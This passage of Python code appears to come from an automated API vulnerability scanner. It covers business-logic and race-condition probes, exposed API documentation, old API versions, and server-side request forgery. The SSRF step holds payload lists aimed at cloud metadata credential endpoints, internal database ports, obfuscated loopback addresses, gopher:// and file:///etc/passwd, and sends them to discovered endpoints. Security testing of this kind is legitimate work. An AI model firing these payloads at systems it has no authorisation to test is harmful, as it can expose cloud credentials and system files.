                    "response_time": 0,
                    "detail": "Server honours Range: bytes=0-9999999 — may allow bandwidth exhaustion",
                })

        log(f"ReDoS/exhaustion: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 22 — Business Logic Flaws                                     #
    # ------------------------------------------------------------------ #

    def _step22_business_logic(self, recon: dict) -> dict:
        section("[22/25] Business Logic Flaws")
        findings = recon.setdefault("business_logic", [])

        logic_payloads = [
            {"amount": -1},
            {"quantity": -999},
            {"price": 0.001},
            {"price": -1},
            {"count": 0},
            {"limit": 99999999},
            {"offset": -1},
        ]

        # Test numeric business fields on POST endpoints
        for ep in recon.get("discovered_endpoints", [])[:10]:
            url = ep.get("url", "")
            if not url or ep.get("status") in (404,):
                continue

            for payload in logic_payloads[:4]:
                r = _post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=8)
                if r and r.status_code in (200, 201):
                    findings.append({
                        "severity": "HIGH",
                        "url": url,
                        "detail": f"Server accepted negative/zero business value: {payload} → HTTP {r.status_code}",
                    })

            # Race condition probe — 5 concurrent requests to same endpoint
            import threading
            results = []
            def _race_req():
                r = _post(url, json={"action": "use_once_token"}, timeout=8)
                if r:
                    results.append(r.status_code)
            threads = [threading.Thread(target=_race_req) for _ in range(5)]
            for t in threads:
                t.start()
            for t in threads:
                t.join(timeout=10)
            if results.count(200) > 1:
                findings.append({
                    "severity": "HIGH",
                    "url": url,
                    "detail": f"Race condition: {results.count(200)}/5 concurrent requests returned 200 — TOCTOU vulnerability",
                })

        log(f"Business logic: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 23 — API Documentation Exposure                               #
    # ------------------------------------------------------------------ #

    def _step23_doc_exposure(self, target: str, recon: dict) -> dict:
        section("[23/25] API Documentation Exposure")
        base = _base_url(target)
        findings = recon.setdefault("doc_exposure", [])

        DOC_PATHS = [
            "/swagger.json", "/swagger.yaml", "/openapi.json", "/openapi.yaml",
            "/api-docs", "/api-docs.json", "/api-docs.yaml",
            "/swagger-ui.html", "/swagger/index.html", "/swagger-ui/",
            "/redoc", "/docs", "/v1/docs", "/v2/docs",
            "/api/swagger.json", "/api/openapi.json",
            "/api/v1/swagger.json", "/api/v2/openapi.yaml",
            "/api/v1/api-docs", "/api/v2/api-docs",
            "/postman.json", "/collection.json",
            "/.well-known/openid-configuration",
        ]

        for path in DOC_PATHS:
            r = _get(base + path, timeout=8)
            if not r or r.status_code != 200:
                continue

            ct = r.headers.get("Content-Type", "")
            doc_type = "unknown"
            if "json" in ct or path.endswith(".json"):
                doc_type = "JSON"
            elif "yaml" in ct or path.endswith(".yaml"):
                doc_type = "YAML"
            elif "html" in ct:
                doc_type = "HTML"

            findings.append({
                "severity": "MEDIUM",
                "url": base + path,
                "type": f"api_doc_{doc_type.lower()}",
                "detail": f"API documentation exposed at {path} ({len(r.text)} bytes)",
            })
            log(f"  API docs found: {base + path}", level="ok")

            # Parse endpoints from OpenAPI/Swagger
            if "json" in ct or path.endswith(".json"):
                try:
                    spec = r.json()
                    # OpenAPI 3.x
                    paths_obj = spec.get("paths", {})
                    if paths_obj:
                        base_paths = list(paths_obj.keys())[:50]
                        for bp in base_paths:
                            ep_url = base + bp
                            recon["discovered_endpoints"].append({
                                "url": ep_url,
                                "source": f"openapi_doc:{path}",
                                "status": None,
                            })
                        findings[-1]["detail"] += f" — extracted {len(base_paths)} endpoint paths"
                except Exception:
                    pass

        log(f"Doc exposure: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 24 — Improper Inventory Management                            #
    # ------------------------------------------------------------------ #

    def _step24_inventory(self, target: str, recon: dict) -> dict:
        section("[24/25] Improper Inventory Management")
        base = _base_url(target)
        findings = recon.setdefault("inventory_findings", [])

        OLD_VERSIONS = [
            "/v0/", "/v1/", "/v2/", "/v3/",
            "/api/v0/", "/api/v1/", "/api/v2/", "/api/v3/",
            "/api/beta/", "/api/alpha/", "/api/legacy/",
            "/api/old/", "/api/internal/", "/api/dev/",
            "/api-test/", "/api-staging/", "/api-shadow/",
            "/mobile/api/v1/", "/app/api/v1/",
        ]

        SENSITIVE_PATHS = [
            "/debug", "/_debug", "/internal", "/admin/debug",
            "/api/debug", "/api/test", "/api/dev",
            "/server-status", "/server-info",
        ]

        current_version = ""
        for ep in recon.get("discovered_endpoints", []):
            url = ep.get("url", "")
            match = re.search(r"/v(\d+)/", url)
            if match:
                current_version = f"v{match.group(1)}"
                break

        for version_path in OLD_VERSIONS:
            probe = base + version_path + "users"
            r = _get(probe, timeout=8)
            if r and r.status_code not in (404, 410, 301):
                v_match = re.search(r"/v(\d+)/", version_path)
                v_label = f"v{v_match.group(1)}" if v_match else version_path.strip("/")
                severity = "HIGH" if current_version and v_label != current_version else "MEDIUM"
                findings.append({
                    "severity": severity,
                    "url": probe,
                    "detail": f"Old API version accessible: {version_path} returned {r.status_code}"
                              + (f" — current is {current_version}" if current_version else ""),
                })
                # Add to discovered endpoints for Phase 2
                recon["discovered_endpoints"].append({"url": probe, "source": "inventory", "status": r.status_code})

        for path in SENSITIVE_PATHS:
            r = _get(base + path, timeout=8)
            if r and r.status_code not in (404, 301):
                findings.append({
                    "severity": "HIGH",
                    "url": base + path,
                    "detail": f"Sensitive endpoint accessible: {path} → {r.status_code}",
                })

        # Deprecation headers
        for ep in recon.get("discovered_endpoints", [])[:10]:
            r = _get(ep.get("url", ""), timeout=8)
            if r:
                if r.headers.get("Sunset") or r.headers.get("Deprecation"):
                    findings.append({
                        "severity": "INFO",
                        "url": ep.get("url", ""),
                        "detail": f"Deprecated endpoint (Sunset: {r.headers.get('Sunset', '?')}, Deprecation: {r.headers.get('Deprecation', '?')}) — may have weaker security controls",
                    })

        log(f"Inventory: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 25 — SSRF Advanced                                            #
    # ------------------------------------------------------------------ #

    def _step25_ssrf_advanced(self, recon: dict) -> dict:
        section("[25/25] SSRF Advanced")
        findings = recon.setdefault("ssrf_advanced", [])

        SSRF_PAYLOADS_ADVANCED = [
            # Cloud metadata
            ("AWS_metadata",    "http://169.254.169.254/latest/meta-data/iam/security-credentials/"),
            ("AWS_metadata_v2", "http://169.254.169.254/latest/meta-data/"),
            ("AWS_IPv6",        "http://[fd00:ec2::254]/latest/meta-data/"),
            ("Azure_metadata",  "http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
            ("GCP_metadata",    "http://metadata.google.internal/computeMetadata/v1/"),
            ("Alibaba_meta",    "http://100.100.100.200/latest/meta-data/"),
            # Internal services
            ("redis",           "http://localhost:6379/"),
            ("postgres",        "http://localhost:5432/"),
            ("mongo",           "http://localhost:27017/"),
            ("elasticsearch",   "http://localhost:9200/"),
            ("memcached",       "http://localhost:11211/"),
            ("internal_admin",  "http://localhost/admin"),
            # IP encoding tricks
            ("decimal_ip",      "http://2130706433/"),
            ("hex_ip",          "http://0x7f000001/"),
            ("octal_ip",        "http://0177.0.0.1/"),
            ("ipv6_loopback",   "http://[::1]/"),
            # Protocol smuggling hints (payload only — not sent directly)
            ("gopher_redis",    "gopher://localhost:6379/_PING"),
            ("file_proto",      "file:///etc/passwd"),
            ("dict_proto",      "dict://localhost:6379/info"),
        ]

        # Find URL/param fields in discovered endpoints
        url_params = ["url", "link", "href", "src", "source", "dest",
                      "destination", "redirect", "callback", "webhook",
                      "target", "endpoint", "host", "domain", "path", "fetch"]

        for ep in recon.get("discovered_endpoints", [])[:15]:
            ep_url = ep.get("url", "")
            if not ep_url:
                continue

            for param in url_params[:5]:
                for label, ssrf_val in SSRF_PAYLOADS_ADVANCED[:8]:
                    # GET param test
                    sep = "&" if "?" in ep_url else "?"
                    probe = f"{ep_url}{sep}{param}={ssrf_val}"
                    r = _get(probe, timeout=10)
                    if r:
                        body_lower = r.text.lower()
                        hits = [k for k in ("ami-id", "instance-id", "computemetadata",
                                            "iam/security", "redis_version", "postgresql",
                                            "mongo", "root:x:0:0") if k in body_lower]
                        if hits:
                            findings.append({
                                "severity": "CRITICAL",
                                "url": probe,
                                "payload": ssrf_val,
                                "detail": f"SSRF confirmed via ?{param} — server response contains: {hits}",
                            })

                    # POST body test
                    r2 = _post(ep_url, json={param: ssrf_val},
                               headers={"Content-Type": "application/json"}, timeout=10)
                    if r2:
                        body_lower = r2.text.lower()
                        hits = [k for k in ("ami-id", "instance-id", "redis_version",
                                            "root:x:0:0", "computemetadata") if k in body_lower]
                        if hits:
                            findings.append({
                                "severity": "CRITICAL",
                                "url": ep_url,
                                "payload": f"{param}={ssrf_val}",
                                "detail": f"SSRF via POST body param '{param}' — response contains: {hits}",
                            })

        log(f"SSRF advanced: {len(findings)} findings", level="ok")
        return recon
